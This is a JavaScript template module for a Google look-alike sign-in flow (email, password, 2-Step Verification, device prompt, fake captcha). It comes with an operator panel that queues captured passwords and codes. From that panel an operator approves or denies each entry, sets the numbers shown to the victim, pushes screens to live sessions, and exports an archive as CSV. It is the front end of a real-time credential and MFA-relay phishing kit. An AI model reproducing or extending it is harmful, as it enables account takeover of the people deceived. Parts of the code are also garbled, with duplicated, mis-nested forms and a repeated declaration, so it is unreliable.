'use strict';

const { METHODS } = require('./methods');
const { SCREENS } = require('./screens');

const G_LOGO = `<svg class="g" width="44" height="44" viewBox="0 0 48 48" aria-label="Google">
<path fill="#EA4335" d="M24 9.5c3.54 0 6.71 1.22 9.21 3.6l6.85-6.85C35.9 2.38 30.47 0 24 0 14.62 0 6.51 5.38 2.56 13.22l7.98 6.19C12.43 13.72 17.74 9.5 24 9.5z"/>
<path fill="#4285F4" d="M46.98 24.55c0-1.57-.15-3.09-.38-4.55H24v9.02h12.94c-.58 2.96-2.26 5.48-4.78 7.18l7.73 6c4.51-4.18 7.09-10.36 7.09-17.65z"/>
<path fill="#FBBC05" d="M10.53 28.59c-.48-1.45-.76-2.99-.76-4.59s.27-3.14.76-4.59l-7.98-6.19C.92 16.46 0 20.12 0 24c0 3.88.92 7.54 2.56 10.78l7.97-6.19z"/>
<path fill="#34A853" d="M24 48c6.48 0 11.93-2.13 15.89-5.81l-7.73-6c-2.15 1.45-4.92 2.3-8.16 2.3-6.26 0-11.57-4.22-13.47-9.91l-7.98 6.19C6.51 42.62 14.62 48 24 48z"/>
</svg>`;

const esc = (s) =>
  String(s ?? '').replace(/[&<>"']/g, (c) =>
    ({ '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;' }[c]));

const ERRORS = {
  empty: 'Enter a value to continue.',
  nouser: "Couldn't find your Google Account.",
  bad: 'Wrong password. Try again or click Forgot password.',
  code: 'Wrong code. Try again.',
  weak: 'Password must be at least 8 characters.',
  taken: 'That email is already in use.',
  gone: 'That request expired. Start over.',
  db: 'Database hiccup. Try again.',
};

const csrfInput = (t) => (t ? `<input type="hidden" name="_csrf" value="${esc(t)}">` : '');
const errorBox = (m) => (m ? `<p class="error is-visible"><span aria-hidden="true">!</span>${esc(m)}</p>` : '');

const field = ({ name, label, type = 'text', value = '', autocomplete = '', invalid = false, autofocus = false }) => `
  <div class="field${invalid ? ' invalid' : ''}">
    <input id="${esc(name)}" name="${esc(name)}" type="${esc(type)}" value="${esc(value)}"
      placeholder=" " autocomplete="${esc(autocomplete)}"${autofocus ? ' autofocus' : ''}>
    <label for="${esc(name)}">${esc(label)}</label>
  </div>`;

const avatar = (seed, name) => {
  const hue = [...(seed || '')].reduce((a, c) => a + c.charCodeAt(0), 0) % 360;
  return `<span class="avatar" style="background:hsl(${hue} 48% 42%)">${esc((name || seed || '?')[0].toUpperCase())}</span>`;
};

const accountChip = (email, name) =>
  `<div class="chip">${avatar(email, name)}<span>${esc(email)}</span><span class="caret"></span></div>`;

const codeBoxes = () => `
<div class="codeboxes" id="codeboxes">
  ${Array.from({ length: 6 }, (_, i) =>
    `<input class="codebox" maxlength="1" inputmode="numeric" pattern="[0-9]"
      aria-label="Digit ${i + 1}" autocomplete="${i === 0 ? 'one-time-code' : 'off'}">`).join('')}
</div>`;

function layout({ title = 'Sign in', content, foot = true, live = true }) {
  return `<!doctype html>
<html lang="en">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>${esc(title)}</title>
<link rel="stylesheet" href="/styles.css">
<script>try { const t = localStorage.getItem('theme'); if (t) document.documentElement.dataset.theme = t; } catch {}</script>
</head>
<body>
<div class="shell">
  <main class="card${content.single ? ' single' : ''}">${content.html}</main>
  ${foot ? `<footer class="foot">
    <button class="lang" type="button">English (United States)<span class="caret"></span></button>
    <nav><a href="#">Help</a><a href="#">Privacy</a><a href="#">Terms</a></nav>
  </footer>` : ''}
</div>
<script src="/app.js" defer></script>
${live ? '<script src="/live.js" defer></script>' : ''}
</body>
</html>`;
}

const split = (left, right) => ({
  html: `<section class="col-left">${left}</section><section class="col-right">${right}</section>`,
});

const single = (html) => ({ single: true, html: `<div class="single-inner">${html}</div>` });

const signInPage = ({ csrf, error, email = '' }) =>
  layout({
    title: 'Sign in',
    content: split(
      `<div class="logo">${G_LOGO}</div><h1>Sign in</h1><p class="sub">Use your Google Account</p>`,
      `<form method="post" action="/api/auth/identify" novalidate>
        ${csrfInput(csrf)}
        ${field({ name: 'email', label: 'Email or phone', type: 'email', value: email, autocomplete: 'username', invalid: Boolean(error), autofocus: true })}
        ${errorBox(ERRORS[error] || '')}
        <a class="link" href="#">Forgot email?</a>
        <p class="guest">Not your computer? Use Guest mode to sign in privately.
          <a class="link" href="#">Learn more about using Guest mode</a></p>
        <div class="row"><a class="btn-text" href="/signup">Create account</a>
          <button class="btn" type="submit">Next</button></div>
      </form>`
    ),
  });

const passwordPage = ({ csrf, email, name, error }) =>
  layout({
    title: 'Sign in',
    content: split(
      `${accountChip(email, name)}<h1>Welcome</h1><p class="sub">${esc(email)}</p>`,
      `<form method="post" action="/api/auth/password" novalidate>
        ${csrfInput(csrf)}
        ${field({ name: 'password', label: 'Enter your password', type: 'password', autocomplete: 'current-password', invalid: Boolean(error), autofocus: true })}
        ${errorBox(ERRORS[error] || '')}
        <label class="show"><input type="checkbox" id="show"> Show password</label>
        <div class="row"><a class="btn-text" href="#">Forgot password?</a>
          <button class="btn" type="submit">Next</button></div>
      </form>`
    ),
  });

const phoneMock = (number) => `
<div class="phone"><div class="phone-screen"><div class="notif">
  <div>Google</div><div class="big" id="pushNumber">${esc(number || '--')}</div><div>Tap Yes to sign in</div>
</div><div class="notif-actions"><span class="yes">Yes</span><span class="no">No</span></div></div></div>`;

const challengePage = ({ csrf, error, mode = 'method', channel = 'sms', masked = '', issued = '', suffix = '' }) => {
  const body =
    mode === 'device'
      ? `<div class="phone"><div class="phone-screen"><div class="notif">
           <div>Google</div><div class="big" id="pushNumber">${esc(suffix || '--')}</div>
           <div>Tap Yes to sign in</div></div>
         <div class="notif-actions"><span class="yes">Yes</span><span class="no">No</span></div></div></div>
         <p class="hint">${esc(masked)}</p>
         <form method="post" action="/api/auth/device">
           ${csrfInput(csrf)}
           <input type="hidden" name="suffix" value="${esc(suffix)}">
           <div class="row"><a class="btn-text" href="/challenge?m=method">Try another way</a>
             <button class="btn" type="submit">Yes, it\u2019s me</button></div>
         </form>`
      : mode === 'method'
      ? `<div class="methods">${METHODS.map((m) =>
          `<a class="method" href="${esc(m.path)}"><span>${esc(m.label)}</span></a>`).join('')}</div>
         <p class="hint">Choose another way to verify.</p>`
      : `<div class="phone small-phone"><div class="phone-screen"><div class="notif">
           <div>${channel === 'email' ? 'Email' : 'Google'}</div>
           <div class="big mono" id="pushNumber">${esc(issued)}</div>
           <div>${channel === 'email' ? 'Recovery code' : 'Verification code'}</div></div></div></div>
         <p class="hint">Sent to ${esc(masked)}.</p>
         <form method="post" action="/api/auth/code" novalidate id="codeForm">
           ${csrfInput(csrf)}
           <input type="hidden" name="code" id="code" value="">
           <input type="hidden" name="channel" value="${esc(channel)}">
           <input type="hidden" name="issued" value="${esc(issued)}">
           ${codeBoxes()}
           ${errorBox(ERRORS[error] || '')}
           <div class="row"><a class="btn-text" href="/challenge?m=method">Try another way</a>
             <button class="btn" type="submit">Next</button></div>
         </form>`;

  const sub =
    mode === 'device' ? 'A prompt was sent to your phone.'
    : mode === 'method' ? 'Choose how you want to verify.'
    : channel === 'authenticator' ? 'Enter the code from your Authenticator app.'
    : channel === 'call' ? 'You will get a call with a code.'
    : channel === 'email' ? 'A code was sent to your recovery email.'
    : 'A code was sent by text message.';

  return layout({
    title: '2-Step Verification',
    content: split(`<h1 class="h-sm">2-Step Verification</h1><p class="sub">${sub}</p>`, body),
  });
};
const deniedPage = () =>
  layout({
    title: "Couldn't verify it's you",
    content: single(`<h1 class="h-sm">Couldn't verify it's you</h1>
      <p class="sub">We couldn't confirm this sign-in. Start again to retry.</p>
      <div class="row end"><a class="btn" href="/">Back to sign in</a></div>`),
  });


const signupPage = ({ csrf, error, email = '', name = '' }) =>
  layout({
    title: 'Create your Google Account',
    content: split(
      `<div class="logo">${G_LOGO}</div><h1 class="h-sm">Create your account</h1>`,
      `<form method="post" action="/api/auth/signup" novalidate>
        ${csrfInput(csrf)}
        ${field({ name: 'name', label: 'Full name', value: name, autocomplete: 'name' })}
        ${field({ name: 'email', label: 'Email', type: 'email', value: email, autocomplete: 'username', invalid: Boolean(error) })}
        ${field({ name: 'password', label: 'Password', type: 'password', autocomplete: 'new-password', invalid: Boolean(error) })}
        ${errorBox(ERRORS[error] || '')}
        <div class="row"><a class="btn-text" href="/">Sign in instead</a>
          <button class="btn" type="submit">Create</button></div>
      </form>`
    ),
  });

const accountPage = ({ csrf, user }) =>
  layout({
    title: 'My Account',
    content: split(
      `<div class="center">${avatar(user.email, user.name)}</div>
       <h1 class="h-sm center">Signed in</h1><p class="sub center">${esc(user.email)}</p>`,
      `<form method="post" action="/api/auth/logout" class="center">
        ${csrfInput(csrf)}<button class="btn ghost" type="submit">Sign out</button></form>`
    ),
  });

const chooseAccountPage = ({ csrf, users }) =>
  layout({
    title: 'Choose an account',
    content: split(
      `<div class="logo">${G_LOGO}</div><h1 class="h-sm">Choose an account</h1>
       <p class="sub">to continue to Google</p>`,
      `<div class="accounts">${users.map((u) =>
        `<form method="post" action="/api/auth/pick">${csrfInput(csrf)}
          <input type="hidden" name="email" value="${esc(u.email)}">
          <button class="method" type="submit">${avatar(u.email, u.name)}
            <span><b>${esc(u.name || u.email)}</b><small>${esc(u.email)}</small></span></button></form>`
      ).join('') || '<p class="hint">No accounts seeded.</p>'}</div>
       <div class="row end"><a class="btn-text" href="/">Use another account</a></div>`
    ),
  });

const noticePage = ({ text, back = '/' }) =>
  layout({
    title: 'Notice',
    content: single(`<h1 class="h-sm">Notice</h1>
      <p class="sub notice-box">${esc(text || 'No notice set.')}</p>
      <div class="row"><a class="btn-text" href="${esc(back)}">Back</a><a class="btn" href="/">Continue</a></div>`),
  });

const blockedPage = () =>
  layout({
    title: "Couldn't sign you in",
    content: single(`<h1 class="h-sm">Couldn't sign you in</h1>
      <p class="sub">This browser or app may not be secure. Try using a different browser.</p>
      <div class="row end"><a class="btn" href="/">Try again</a></div>`),
  });

const captchaPage = () =>
  layout({
    title: "Verify it's you",
    content: single(`<h1 class="h-sm">Verify it's you</h1>
      <p class="sub">Complete the check to continue.</p>
      <div class="frozen-captcha"><div class="captcha-box" data-state="loading"></div>
        <span>I'm not a robot</span><small>reCAPTCHA</small></div>
      <div class="row end"><a class="btn" href="/challenge?m=code">Continue</a></div>`),
  });

const passkeyPage = () =>
  layout({
    title: 'Create a passkey',
    content: single(`<h1 class="h-sm">Create a passkey</h1>
      <p class="sub">Sign in faster next time with your fingerprint or screen lock.</p>
      <div class="passkey">${G_LOGO}</div>
      <div class="row"><a class="btn-text" href="/challenge?m=code">Not now</a>
        <a class="btn" href="/account">Continue</a></div>`),
  });

const errorPage = () =>
  layout({
    title: 'Something went wrong',
    content: single(`<h1 class="h-sm">Something went wrong</h1>
      <p class="sub">Try again in a moment.</p>
      <div class="row end"><a class="btn" href="/">Back</a></div>`),
  });

const waitingPage = ({ id, back, title, phone, csrf, denied = '' }) =>
  layout({
    title,
    content: single(`
      <div id="wait" data-id="${esc(id)}" data-back="${esc(back)}" data-csrf="${esc(csrf || '')}">
        <div class="progress${denied ? '' : ' is-active'}"></div>
        <h1 class="h-sm">${esc(title)}</h1>
        <p class="sub">Hold on — this needs a human to approve it.</p>
        ${phone ? phoneMock() : ''}
        <p class="error${denied ? ' is-visible' : ''}" id="waitError"${denied ? '' : ' hidden'}>${denied ? esc(denied) : ''}</p>
        <div class="row"><a class="btn-text" href="${esc(back)}">${denied ? 'Back' : 'Cancel'}</a></div>
      </div>`),
  });

/* ------------------------------------------------------------- admin */

const NAV = [
  ['queue', '/admin', 'Queue'],
  ['sessions', '/admin/sessions', 'Live sessions'],
  ['archive', '/admin/archive', 'Archive'],
  ['accounts', '/admin/accounts', 'Accounts'],
  ['health', '/admin/health', 'Health'],
  ['settings', '/admin/settings', 'Settings'],
];

const qstr = (token) => (token ? `?t=${encodeURIComponent(token)}` : '');

function adminLayout({ section, token, title, sub = '', body }) {
  const q = qstr(token);
  return `<!doctype html>
<html lang="en">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>${esc(title)} · Operator</title>
<link rel="stylesheet" href="/styles.css">
<link rel="stylesheet" href="/admin.css">
</head>
<body class="admin">
<aside class="side">
  <div class="side-brand">relay</div>
  <nav>${NAV.map(([id, href, label]) =>
    `<a href="${href}${q}"${id === section ? ' class="on"' : ''}>${label}</a>`).join('')}</nav>
  <a class="side-out" href="/">Open site</a>
</aside>
<main class="main">
  <header class="main-head">
    <div><h1>${esc(title)}</h1>${sub ? `<p class="muted">${sub}</p>` : ''}</div>
    <button class="btn ghost" type="button" data-reload>Reload</button>
  </header>
  ${body}
</main>
<script src="/admin.js" defer></script>
</body>
</html>`;
}

const stamp = (ms) => new Date(Number(ms)).toISOString().replace('T', ' ').slice(0, 19);
const ago = (ms) => {
  const s = Math.round((Date.now() - Number(ms)) / 1000);
  return s < 60 ? `${s}s` : s < 3600 ? `${Math.round(s / 60)}m` : `${Math.round(s / 3600)}h`;
};

const entryCard = ({ r, token, csrf, showSid = false }) => {
  const q = qstr(token);
  return `<article class="entry">
    <div class="entry-top">
      <span class="badge">${esc(r.step)}</span>
      ${r.number ? `<span class="num">#${esc(r.number)}</span>` : ''}
      <span class="muted" title="${stamp(r.created_at)}">${ago(r.created_at)} ago</span>
      <button class="mini" type="button" data-copy="${esc(r.value || '')}">copy</button>
    </div>
    <code class="entry-value">${esc(r.value || '(empty)')}</code>
    ${showSid ? `<a class="sid" href="/admin/sessions/${esc(r.sid)}${q}">${esc(r.sid.slice(0, 8))}</a>` : ''}
    ${r.note ? `<p class="note">${esc(r.note)}</p>` : ''}
${r.issued ? `<p class="note">issued <code>${esc(r.issued)}</code>${r.channel ? ` · ${esc(r.channel)}` : ''}</p>` : ''}
    <div class="entry-actions">
      ${r.issued ? `<p class="note">issued <code>${esc(r.issued)}</code>${r.channel ? ` \u00b7 ${esc(r.channel)}` : ''}</p>` : ''}
    <div class="entry-actions">
      <form method="post" action="/admin/decide${q}">
        ${csrfInput(csrf)}<input type="hidden" name="id" value="${esc(r.id)}">
        <button class="btn sm" name="status" value="approved">Approve</button>
        <button class="btn sm ghost" name="status" value="denied" data-confirm="Send back to the method list?">Deny \u2192 retry</button>
        <button class="btn sm ghost" name="status" value="total" data-confirm="Deny completely?">Deny \u2192 end</button>
      </form>
      ${r.step === 'device' || r.step === 'code' ? `<form method="post" action="/admin/suffix${q}" class="inline">
        ${csrfInput(csrf)}<input type="hidden" name="sid" value="${esc(r.sid)}">
        <input name="suffix" placeholder="42" inputmode="numeric" maxlength="2">
        <button class="btn sm ghost">Digits</button>
      </form>` : ''}
      <form method="post" action="/admin/number${q}" class="inline">
        ${csrfInput(csrf)}<input type="hidden" name="id" value="${esc(r.id)}">
        <input name="number" placeholder="code" maxlength="6">
        <button class="btn sm ghost">Set code</button>
      </form>
      <form method="post" action="/admin/note${q}" class="inline">
        ${csrfInput(csrf)}<input type="hidden" name="id" value="${esc(r.id)}">
        <input name="note" placeholder="note"><button class="btn sm ghost">Save</button>
      </form>
    </div>    </div>      <form method="post" action="/admin/decide${q}">
        ${csrfInput(csrf)}<input type="hidden" name="id" value="${esc(r.id)}">
        <button class="btn sm" name="status" value="approved">Approve</button>
        <button class="btn sm ghost" name="status" value="denied">Deny</button>
      </form>
      <form method="post" action="/admin/number${q}" class="inline">
        ${csrfInput(csrf)}<input type="hidden" name="id" value="${esc(r.id)}">
        <input name="number" placeholder="42" inputmode="numeric" maxlength="2">
        <button class="btn sm ghost">Set</button>
      </form>
      <form method="post" action="/admin/note${q}" class="inline">
        ${csrfInput(csrf)}<input type="hidden" name="id" value="${esc(r.id)}">
        <input name="note" placeholder="note"><button class="btn sm ghost">Save</button>
      </form>
    </div>
  </article>`;
};

const adminQueue = ({ open, token, csrf, stats }) =>
  adminLayout({
    section: 'queue', token, title: 'Queue',
    sub: `${open.length} waiting · ${stats.approved} approved · ${stats.denied} denied · ${stats.expired} expired`,
    body: open.length
      ? `<div class="entries">${open.map((r) => entryCard({ r, token, csrf, showSid: true })).join('')}</div>`
      : '<p class="empty">Nothing waiting.</p>',
  });

const adminSessions = ({ rows, token }) => {
  const q = qstr(token);
  return adminLayout({
    section: 'sessions', token, title: 'Live sessions', sub: `${rows.length} tracked`,
    body: `<div class="entries">${rows.map((s) => `<article class="entry">
        <div class="entry-top">
          <span class="badge">${esc(s.stage || 'new')}</span>
          ${s.open ? `<span class="num">${s.open} open</span>` : ''}
          <span class="muted">${ago(s.last_seen)} ago</span>
        </div>
        <code class="entry-value">${esc(s.email || '(no email)')}</code>
        <a class="sid" href="/admin/sessions/${esc(s.id)}${q}">${esc(s.id.slice(0, 12))}</a>
      </article>`).join('') || '<p class="empty">No sessions yet.</p>'}</div>`,
  });
};

const adminSession = ({ session, rows, token, csrf }) => {
  const q = qstr(token);
  return adminLayout({
    section: 'sessions', token, title: session.email || 'Session',
    sub: `${session.id} · stage ${session.stage || 'none'} · seen ${ago(session.last_seen)} ago`,
    body: `
      <section class="panel-block">
        <h2>Direct this client</h2>
        <p class="muted">The client moves within a few seconds. Approval still applies on gated screens.</p>
        <form method="post" action="/admin/sessions/${esc(session.id)}/push${q}" class="picker">
          ${csrfInput(csrf)}
          <select name="screen">${SCREENS.map((s) =>
            `<option value="${esc(s.id)}">${esc(s.label)}</option>`).join('')}</select>
          <input name="note" placeholder="optional note">
          <button class="btn sm">Push</button>
        </form>
        <div class="entry-actions">
          <form method="post" action="/admin/sessions/${esc(session.id)}/done${q}">
            ${csrfInput(csrf)}<button class="btn sm ghost">Mark signed in</button></form>
          <form method="post" action="/admin/sessions/${esc(session.id)}/kill${q}">
            ${csrfInput(csrf)}<button class="btn sm ghost" data-confirm="Forget this session?">Forget</button></form>
        </div>
      </section>
      <section class="panel-block">
        <h2>History</h2>
        <div class="entries">${rows.map((r) => `<article class="entry">
          <div class="entry-top">
            <span class="badge">${esc(r.step)}</span>
            <span class="state state-${esc(r.status)}">${esc(r.status)}</span>
            <span class="muted">${stamp(r.created_at)}</span>
          </div>
          <code class="entry-value">${esc(r.value || '(empty)')}</code>
          ${r.reason ? `<p class="note">${esc(r.reason)}</p>` : ''}
        </article>`).join('') || '<p class="empty">No entries.</p>'}</div>
      </section>`,
  });
};

const adminArchive = ({ rows, total, token, csrf, f }) => {
  const q = token ? `&t=${encodeURIComponent(token)}` : '';
  const page = Math.floor(f.offset / f.limit) + 1;
  return adminLayout({
    section: 'archive', token, title: 'Archive', sub: `${total} matching · kept 90 days`,
    body: `
      <form method="get" action="/admin/archive" class="filters">
        ${token ? `<input type="hidden" name="t" value="${esc(token)}">` : ''}
        <input name="q" value="${esc(f.q)}" placeholder="search value or step">
        <select name="status">${['', 'approved', 'denied', 'expired'].map((s) =>
          `<option value="${s}"${f.status === s ? ' selected' : ''}>${s || 'any status'}</option>`).join('')}</select>
        <select name="step">${['', 'email', 'password', 'code', 'device', 'choice'].map((s) =>
          `<option value="${s}"${f.step === s ? ' selected' : ''}>${s || 'any step'}</option>`).join('')}</select>
        <input name="from" type="date" value="${esc(f.from)}">
        <input name="to" type="date" value="${esc(f.to)}">
        <button class="btn sm">Filter</button>
        <a class="btn sm ghost" href="/admin/archive.csv?t=${esc(token)}&q=${encodeURIComponent(f.q)}&status=${encodeURIComponent(f.status)}&step=${encodeURIComponent(f.step)}">CSV</a>
      </form>
      <table class="grid">
        <thead><tr><th>When</th><th>Step</th><th>Value</th><th>State</th><th>Session</th></tr></thead>
        <tbody>${rows.map((r) => `<tr>
          <td class="muted">${stamp(r.created_at)}</td>
          <td><span class="badge">${esc(r.step)}</span></td>
          <td><code>${esc(r.value || '')}</code></td>
          <td><span class="state state-${esc(r.status)}">${esc(r.status)}</span></td>
          <td><a href="/admin/sessions/${esc(r.sid)}${qstr(token)}">${esc(r.sid.slice(0, 8))}</a></td>
        </tr>`).join('') || '<tr><td colspan="5" class="empty">No matches.</td></tr>'}</tbody>
      </table>
      <p class="muted small">Page ${page}${total > f.offset + f.limit
        ? ` · <a href="/admin/archive?q=${encodeURIComponent(f.q)}&status=${encodeURIComponent(f.status)}&step=${encodeURIComponent(f.step)}&offset=${f.offset + f.limit}${q}">next</a>`
        : ''}</p>`,
  });
};

const adminAccounts = ({ users, token, csrf }) =>
  adminLayout({
    section: 'accounts', token, title: 'Accounts', sub: `${users.length} known`,
    body: `
      <form method="post" action="/admin/accounts/add${qstr(token)}" class="panel-block filters">
        ${csrfInput(csrf)}
        <input name="email" type="email" placeholder="email" required>
        <input name="name" placeholder="name">
        <input name="phone" placeholder="phone">
        <input name="password" placeholder="password (optional)">
        <button class="btn sm">Add</button>
      </form>
      <table class="grid">
        <thead><tr><th>Email</th><th>Name</th><th>Phone</th><th></th></tr></thead>
        <tbody>${users.map((u) => `<tr>
          <td><code>${esc(u.email)}</code></td>
          <td>${esc(u.name || '')}</td>
          <td>${esc(u.phone || '')}</td>
          <td><form method="post" action="/admin/accounts/${u.id}/delete${qstr(token)}">
            ${csrfInput(csrf)}
            <button class="btn sm ghost" data-confirm="Delete ${esc(u.email)}?">Delete</button></form></td>
        </tr>`).join('') || '<tr><td colspan="4" class="empty">No accounts.</td></tr>'}</tbody>
      </table>`,
  });

const adminHealth = ({ engine, bot, db, counts, token }) =>
  adminLayout({
    section: 'health', token, title: 'Health', sub: 'read-only',
    body: `<table class="grid"><tbody>
      <tr><th>Database</th><td><span class="state state-${db.ok ? 'approved' : 'denied'}">${db.ok ? 'ok' : 'down'}</span> <span class="muted">${esc(db.detail)}</span></td></tr>
      <tr><th>Engine</th><td><span class="state state-${engine.ok ? 'approved' : 'denied'}">${engine.ok ? 'ok' : 'down'}</span> <span class="muted">${esc(engine.detail)}</span></td></tr>
      <tr><th>Telegram</th><td><span class="state state-${bot.ok ? 'approved' : 'denied'}">${bot.ok ? 'ok' : 'off'}</span> <span class="muted">${esc(bot.detail)}</span></td></tr>
      <tr><th>Entries</th><td>${counts.open} open · ${counts.approved} approved · ${counts.denied} denied · ${counts.expired} expired · ${counts.total} total</td></tr>
    </tbody></table>`,
  });

const adminSettings = ({ values, token, csrf }) =>
  adminLayout({
    section: 'settings', token, title: 'Settings', sub: 'applies to every new client',
    body: `<form method="post" action="/admin/settings${qstr(token)}" class="panel-block">
      ${csrfInput(csrf)}
      <label class="stack">Default screen for a new client
        <select name="default_screen">${['', ...SCREENS.map((s) => s.id)].map((id) =>
          `<option value="${esc(id)}"${values.default_screen === id ? ' selected' : ''}>${
            id ? esc(SCREENS.find((s) => s.id === id).label) : 'sign-in (default)'}</option>`).join('')}</select>
      </label>
      <label class="stack">Notice text
        <textarea name="notice_text" rows="4">${esc(values.notice_text)}</textarea>
      </label>
      <button class="btn sm">Save</button>
    </form>`,
  });

const { METHODS } = require('./methods');

module.exports = {
  G_LOGO, esc, ERRORS, csrfInput, errorBox, field, avatar, adminAccounts, codeBoxes,
  layout, signInPage, passwordPage, challengePage, signupPage, accountPage,
  chooseAccountPage, noticePage, blockedPage, captchaPage, passkeyPage, errorPage,
  waitingPage, adminQueue, adminSessions, adminSession, adminArchive, adminHealth, adminSettings, deniedPage,
};
